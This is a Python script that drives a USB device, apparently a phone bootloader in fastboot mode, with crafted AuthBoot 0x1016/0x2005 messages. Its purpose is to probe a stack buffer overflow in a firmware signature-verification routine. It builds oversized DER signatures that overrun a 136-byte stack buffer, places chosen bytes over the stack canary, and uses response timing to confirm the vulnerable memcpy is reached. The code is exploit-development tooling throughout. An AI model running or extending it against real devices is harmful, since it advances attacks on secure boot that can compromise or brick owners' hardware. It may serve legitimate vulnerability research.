#!/usr/bin/env python3
"""Probe the AuthBoot/RTAS NVSIG response path (0x1016 challenge + 0x2005).

Goal: reach the 0x2005 heap verifier 0x8f65c750 and its stack memcpy in
0x8f65b85c WITHOUT corrupting the stack canary, and detect reachability
by timing (hash + ECDSA verify) after the message.

Sequence per trial:
  0x2000 device-info        -> sets state[0]=1 (and resets state)
  0x1016 (NVSIG, small c)   -> sets state+0x75c=1, initializes the heap
                               context, replies 0x2004 challenge
  0x2005 crafted response   -> block1 minimal LTV {len,tag}={0,5},{0,6};
                               block2 DER 30 81 len 02 sl <sig> 02 r4 <x>
  0x2000 ping               -> measures how long the 0x2005 held the
                               AuthBoot thread (hash+verify vs early fail)

Any 0x2005 with sl > 136 overflows the 136-byte stack buffer
(sp+0x4c) in 0x8f65b85c; sl=136 fills it exactly (no overflow).
"""
import argparse
import os
import ctypes as C
import struct
import sys
import time

LIB = C.CDLL("libusb-1.0.so.0")
VID, PID = 0x0FCA, 0x8040
EP0_OUT, EP0_IN = 0x01, 0x81
EP1_OUT, EP1_IN = 0x02, 0x82


class Desc(C.Structure):
    _fields_ = [("bLength", C.c_uint8), ("bDescriptorType", C.c_uint8),
                ("bcdUSB", C.c_uint16), ("bDeviceClass", C.c_uint8),
                ("bDeviceSubClass", C.c_uint8), ("bDeviceProtocol", C.c_uint8),
                ("bMaxPacketSize0", C.c_uint8), ("idVendor", C.c_uint16),
                ("idProduct", C.c_uint16), ("bcdDevice", C.c_uint16),
                ("iManufacturer", C.c_uint8), ("iProduct", C.c_uint8),
                ("iSerial", C.c_uint8), ("bNumConfig", C.c_uint8)]

LIB.libusb_init.argtypes = [C.POINTER(C.c_void_p)]
LIB.libusb_get_device_list.argtypes = [C.c_void_p, C.POINTER(C.POINTER(C.c_void_p))]
LIB.libusb_get_device_descriptor.argtypes = [C.c_void_p, C.POINTER(Desc)]
LIB.libusb_open.argtypes = [C.c_void_p, C.POINTER(C.c_void_p)]
LIB.libusb_claim_interface.argtypes = [C.c_void_p, C.c_int]
LIB.libusb_release_interface.argtypes = [C.c_void_p, C.c_int]
LIB.libusb_close.argtypes = [C.c_void_p]
LIB.libusb_free_device_list.argtypes = [C.POINTER(C.c_void_p), C.c_int]
LIB.libusb_exit.argtypes = [C.c_void_p]
LIB.libusb_bulk_transfer.argtypes = [C.c_void_p, C.c_ubyte, C.c_char_p,
                                     C.c_int, C.POINTER(C.c_int), C.c_uint]


def open_dev():
    ctx = C.c_void_p()
    LIB.libusb_init(C.byref(ctx))
    devs = C.POINTER(C.c_void_p)()
    n = LIB.libusb_get_device_list(ctx, C.byref(devs))
    target = None
    for i in range(n):
        d = Desc()
        if LIB.libusb_get_device_descriptor(devs[i], C.byref(d)) == 0:
            if d.idVendor == VID and d.idProduct == PID:
                target = devs[i]
    if target is None:
        print("no 0fca:8040 (fastboot) device")
        return None
    h = C.c_void_p()
    if LIB.libusb_open(target, C.byref(h)) != 0:
        print("open failed")
        return None
    LIB.libusb_free_device_list(devs, 1)
    if LIB.libusb_claim_interface(h, 0) or LIB.libusb_claim_interface(h, 1):
        print("claim failed")
        LIB.libusb_close(h)
        return None
    return ctx, h


def out(h, ep, data, timeout=3000):
    buf = C.create_string_buffer(data, max(len(data), 1))
    x = C.c_int(0)
    rc = LIB.libusb_bulk_transfer(h, ep, buf, len(data), C.byref(x), timeout)
    return rc, x.value


def inn(h, ep, n, timeout):
    buf = C.create_string_buffer(n)
    x = C.c_int(0)
    rc = LIB.libusb_bulk_transfer(h, ep, buf, n, C.byref(x), timeout)
    return rc, buf.raw[:x.value]


def read_n(h, ep, n, timeout=1500, chunk=1024):
    got = b""
    t0 = time.monotonic()
    while len(got) < n:
        left = int((timeout - (time.monotonic() - t0)) * 1000)
        if left <= 0:
            break
        rc, d = inn(h, ep, min(chunk, n - len(got)), left)
        if rc != 0 or not d:
            break
        got += d
    return got


def dev_info_msg():
    return (bytes.fromhex("0187a7bb") + (0x2000).to_bytes(4, "little")
            + (0x00010003).to_bytes(4, "little") + b"Linux\0".ljust(16, b"\0"))


def msg_1016_small(c=16):
    m = bytearray(300)
    m[0:4] = bytes.fromhex("0187a7bb")
    struct.pack_into("<I", m, 4, 0x1016)
    m[8:10] = b"A\0"
    for i in range(40, 296):
        m[i] = 0x42
    struct.pack_into("<I", m, 296, c)
    return bytes(m)


def msg_2005(sl=136, canary=0, block1=b"\x00\x05\x00\x06", r4=1):
    sig = bytearray([0x43]) * sl
    if sl > 136:
        # bytes 136..139 of the data land on the stack canary
        off = 136
        sig[off:off + 4] = canary.to_bytes(4, "little")
    len2 = sl + r4 + 7
    block2 = bytearray([0x30, 0x81, (len2 - 3) & 0xFF, 0x02, sl & 0xFF])
    block2 += sig
    block2 += bytes([0x02, r4 & 0xFF]) + bytes([0x00]) * r4
    assert len(block2) == len2, (len(block2), len2)
    len1 = len(block1)
    r7 = len1 + len2 + 4
    assert r7 <= 512, r7
    m = bytearray(12 + r7)
    m[0:4] = bytes.fromhex("0187a7bb")
    struct.pack_into("<I", m, 4, 0x2005)
    struct.pack_into("<I", m, 8, 0)
    struct.pack_into("<H", m, 12, len1)
    struct.pack_into("<H", m, 14, len2)
    m[16:16 + len1] = block1
    m[16 + len1:16 + len1 + len2] = block2
    return bytes(m)


def one_trial(h, valid_block1, sl, canary, verbose=False):
    # state[0] must be 1 here (from previous ping / initial dev-info)
    rc, tx = out(h, EP1_OUT, msg_1016_small())
    if rc != 0:
        print("  1016 out failed", rc)
        return None
    chal = read_n(h, EP1_IN, 524, 1500)
    if len(chal) < 524:
        print("  1016 challenge short", len(chal))
    block1 = b"\x00\x05\x00\x06" if valid_block1 else b"\x00\x00\x00\x00"
    rc, tx = out(h, EP1_OUT, msg_2005(sl=sl, canary=canary, block1=block1))
    if rc != 0:
        print("  2005 out failed", rc)
        return None
    # Ping: reply order is FIFO, so this includes the 0x2005 processing.
    t0 = time.monotonic()
    rc, tx = out(h, EP1_OUT, dev_info_msg())
    d = read_n(h, EP1_IN, 548, 2500)
    dt = (time.monotonic() - t0) * 1000.0
    if verbose:
        print(f"  ping rc={rc} n={len(d)} dt={dt:.1f}ms")
    return dt if len(d) >= 548 else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--trials", type=int, default=5)
    ap.add_argument("--sl", type=int, default=136,
                    help="signature length (<=136 fills the buffer)")
    ap.add_argument("--canary", type=lambda s: int(s, 0), default=0,
                    help="4 bytes written at data offset 136 (canary)")
    ap.add_argument("--valid-block1", action="store_true",
                    help="use the minimal LTV block1 with tags 5/6")
    a = ap.parse_args()
    dev = open_dev()
    if not dev:
        sys.exit(2)
    ctx, h = dev
    try:
        # initial device-info to set state[0]=1
        out(h, EP1_OUT, dev_info_msg())
        d = read_n(h, EP1_IN, 548, 2500)
        print(f"session dev-info: {len(d)} bytes")
        base = []
        test = []
        for i in range(a.trials):
            base.append(one_trial(h, False, a.sl, a.canary))
            test.append(one_trial(h, a.valid_block1, a.sl, a.canary))
            print(f"trial {i}: base={base[-1]} test={test[-1]}")
        b = [x for x in base if x is not None]
        t = [x for x in test if x is not None]
        if b and t:
            print(f"median base={sorted(b)[len(b)//2]:.1f}ms "
                  f"median test={sorted(t)[len(t)//2]:.1f}ms")
    finally:
        # A wedged LK makes libusb_close/release block in the kernel;
        # skip cleanup and let the OS close the fds.
        os._exit(0)


if __name__ == "__main__":
    main()
